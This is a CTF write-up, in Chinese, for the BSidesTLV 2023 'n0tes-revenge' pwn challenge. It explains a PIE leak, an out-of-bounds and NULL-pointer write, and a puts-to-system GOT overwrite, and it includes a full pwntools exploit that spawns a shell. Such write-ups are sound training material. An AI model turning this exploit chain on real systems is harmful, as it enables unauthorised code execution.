# n0tes-revenge Writeup

> BSidesTLV CTF 2023 · Category: **pwn** · Author of challenge: 0x_shaq
> Connection: `nc target 8080` (socat-wrapped binary `n0tes-revenge`)
> Binary: 64-bit ELF, PIE, Canary, NX, FORTIFY, **No RELRO**
> Target image: `debian:12-slim` → libc = **glibc 2.36-9+deb12u** (Debian 12)

## 题目信息
- 比赛：BSidesTLV CTF 2023
- 类别：pwn
- 描述：Last year you defeated my notes software. But this year I wrote my own allocator. No more ptmalloc primitives for you hackers!
- 目标：拿到 shell 并读取 `/usr/src/app/flag.txt`
- 原始 flag（已脱敏）：`***REDACTED***`

## 程序行为概览
菜单循环（`>> ` 提示符），每次操作后会重新打印 banner + 菜单：
1. **New note** —— 从自定义 allocator 拿一个 chunk，用 `fgets(note, 0x100, stdin)` 读内容。
2. **Edit note** —— 输入一个偏移 `index`（`scanf("%ld")`，**仅检查 `< 0`**），先 `fwrite(&note[index], 1, 16, stdout)` 打印该位置 16 字节，再让你输入最多 16 字节写回 `note[index + i]`。
3. **Show note** —— `printf("Content: %s", note)`。
4. **Delete note** —— 未实现，仅 `printf("[delete_note@%p] :: Not yet implemented\n", deleteNote)`，**泄露 deleteNote 自身地址**。
- 非法选项会 `exit(0)`，所以**不要输入非 1-4 的数字**。

## 关键函数 / 全局变量（偏移，PIE 下需加 base）
| 符号 | 偏移 | 说明 |
|------|------|------|
| `deleteNote` | `0x11f9` | 只打印自己地址，用于泄露 PIE base |
| `initHeap` (custom allocator init) | `0x1299` | `mmap(0,0x1000,RW,MAP_PRIVATE|MAP_ANON)`，切成 16 个 0x100 chunk |
| `customMalloc` | `0x1313` | bump allocator，每次返回 `top` 并 `top += 0x100`；16 次后返回 **0** |
| `newNote` | `0x13d9` | `note = customMalloc(); fgets(note,0x100,stdin)` |
| `editNote` | `0x146e` | 偏移可任意正值 → OOB 读写；`note==0` 时变绝对地址读写 |
| `note` (global) | `0x3718` | 当前 note 指针，初始化为 `-1` |
| `banner` (global buffer) | `0x3740` | banner.txt 内容（256 字节） |
| GOT `puts` | `0x36a0` | 无 RELRO，可改 |
| GOT `fgets` | `0x36c8` | |
| GOT `fwrite` | `0x36f8` | |

## 三个漏洞
1. **PIE 泄露**：`deleteNote`（选项 4）用 `%p` 打印自己地址。`base = leak - 0x11f9`。
2. **editNote 无上界 OOB**：偏移只判 `< 0`，可取任意大正值；既能 `fwrite` 读 16 字节，又能写 16 字节。
3. **NULL 指针解引用**：`customMalloc` 用尽后返回 `0`，`newNote` 把 `note` 设为 `0`；而 `editNote`/`showNote` 只检查 `note == -1`，**不检查 0**。于是 `note[index]` 即 `*(0 + index)` = **绝对地址读写**。

## 目标 libc 偏移（Debian 12 glibc 2.36-9+deb12u，已实测）
```
puts      = 0x77980
system    = 0x4c490
/bin/sh   = 0x197031
fgets     = 0x76040
```
→ `libc_base = puts_addr - 0x77980`；`system = libc_base + 0x4c490`。
> 注：偏移仅适用于该 libc 版本。若运行环境不同，可泄露 `puts` 与 `fgets` 两个地址，用差值 `puts-fgets = 0x1940` 在 libc-database / libc.rip 上反查，或直接从 target 镜像（`debian:12-slim`）里取 `/usr/lib/x86_64-linux-gnu/libc.so.6` 算偏移。

## 解题流程（已实测可拿 shell）
1. **泄露 PIE base**：选项 4，解析 `[delete_note@0x...]` 里的十六进制，`base = addr - 0x11f9`。
2. **把 `note` 变成 NULL**：连续 `New note` **17 次**（前 16 次成功耗尽 allocator，第 17 次 `customMalloc` 返回 0 → `note = 0`）。
3. **绝对地址写 banner**：`Edit note`，偏移填 `0x3740 + base`，内容填 `/bin/sh\0`。此时 `note=0`，写入 `0 + (0x3740+base)` = banner 缓冲区。
4. **泄露 libc puts**：再 `Edit note`，偏移填 `0x36a0 + base`（puts GOT）。程序会先 `fwrite` 出该 GOT 项 16 字节，其中前 8 字节即 puts 的运行时地址 → 解析得 `puts_addr`。
5. **算 system**：`libc_base = puts_addr - 0x77980`，`system = libc_base + 0x4c490`。
6. **覆盖 puts GOT**：在第 4 步那次的“New content”处，把 8 字节 `p64(system)` 写回 puts GOT。
7. **触发 shell**：返回主循环后，`showOptionsAndBanner()` 调用 `puts(banner)`，此时 `puts` 已是 `system`、`banner` 是 `/bin/sh` → `system("/bin/sh")` → 拿到 shell。再 `cat /usr/src/app/flag.txt`。

### 为什么是 puts(banner) 触发？
`showOptionsAndBanner`：`puts(banner); puts("1. New note"); ...`。把 `puts` GOT 改成 `system`、把 `banner` 改成 `/bin/sh` 后，**第一次** `puts(banner)` 就执行 `system("/bin/sh")` 直接起 shell。后续 `puts("1. ...")` 会变成 `system("1. New note")`（无害失败），不影响已起的 shell。

## 完整 PoC（pwntools，实测可拿 flag）
```python
from pwn import *
context.arch = 'amd64'

DELETE_OFF  = 0x11f9   # deleteNote
BANNER_OFF  = 0x3740   # banner buffer
GOT_PUTS    = 0x36a0   # puts GOT
LIBC_PUTS   = 0x77980  # debian12 glibc 2.36
LIBC_SYSTEM = 0x4c490

r = remote('target', 8080)

def menu(n):
    r.recvuntil(b'>> '); r.sendline(str(n).encode())

def new_note(content):
    menu(1)
    msg = r.recvuntil(b': ')
    if b'Error' in msg or b'not enough' in msg:
        return False
    r.sendline(content); return True

def edit_leak(index):
    # 进入 edit，先拿到 note+index 处的 16 字节，并停在 "New content" 提示
    menu(2)
    r.sendlineafter(b'Offset: ', str(index).encode())
    r.recvuntil(b':\n----\n')
    prev = r.recvuntil(b'\n----\n[>] New content')
    return prev[:-len(b'\n----\n[>] New content')]

def edit_write(index, content):
    edit_leak(index)
    r.sendlineafter(b'(up to 16 chars): ', content)

# 1) PIE 泄露
menu(4); r.recvuntil(b'@')
delete_addr = int(r.recvuntil(b']')[:-1], 16)
base = delete_addr - DELETE_OFF
log.info(f"PIE base = {hex(base)}")

# 2) 17 次 new_note -> note = NULL
for _ in range(16):
    new_note(b'A'*8)
new_note(b'fail')   # 第 17 次: note 置 0
log.info("note 全局指针已为 NULL -> 绝对地址读写")

# 3) banner <- "/bin/sh"
edit_write(BANNER_OFF + base, b'/bin/sh\x00')

# 4) 泄露 puts@GOT
leaked = edit_leak(GOT_PUTS + base)
puts_addr = u64(leaked[:8])
libc_base = puts_addr - LIBC_PUTS
system_addr = libc_base + LIBC_SYSTEM
log.info(f"puts = {hex(puts_addr)}, libc base = {hex(libc_base)}, system = {hex(system_addr)}")

# 5) 覆盖 puts GOT <- system（仍在第 4 步的 New content 提示处）
r.sendlineafter(b'(up to 16 chars): ', p64(system_addr))

# 6) 主循环 puts(banner) == system("/bin/sh") -> shell
r.sendline(b'cat /usr/src/app/flag.txt')
r.interactive()
```

## 调试 / 注意事项
- `Edit note` 写循环遇 `\n`(`0x0a`) 即停，故写 `p64(system)` 时若含 `0x0a` 会被截断。`system` 偏移 `0x4c490`，低字节不含 `0x0a`，正常 libc base 也通常不含；若遇到可改写其它 GOT（如 `fgets`→`system`，用 `gets` 风格）或分段写。
- `fgets(note,0x100,stdin)` 读内容时**会保留换行**并补 `\0`；不影响主流程。
- `deleteNote` 的 `%p` 输出形如 `0x5555xxxx1f9`，注意取到 `]` 前为止。
- 第 17 次 `new_note` 会打印 `[!] Error, not enough memory`（因为 `customMalloc` 返回 0），属正常；此时 `note` 已是 0。
- 拿到 shell 后读 flag：`cat /usr/src/app/flag.txt`（Dockerfile 中 `ADD flag.txt ... /usr/src/app/`）。

## 参考
- 原始官方/社区 writeup（realgam3 / N04M1st3r）：https://ctftime.org/writeup/37357
- 原始 flag（已脱敏）：`***REDACTED***`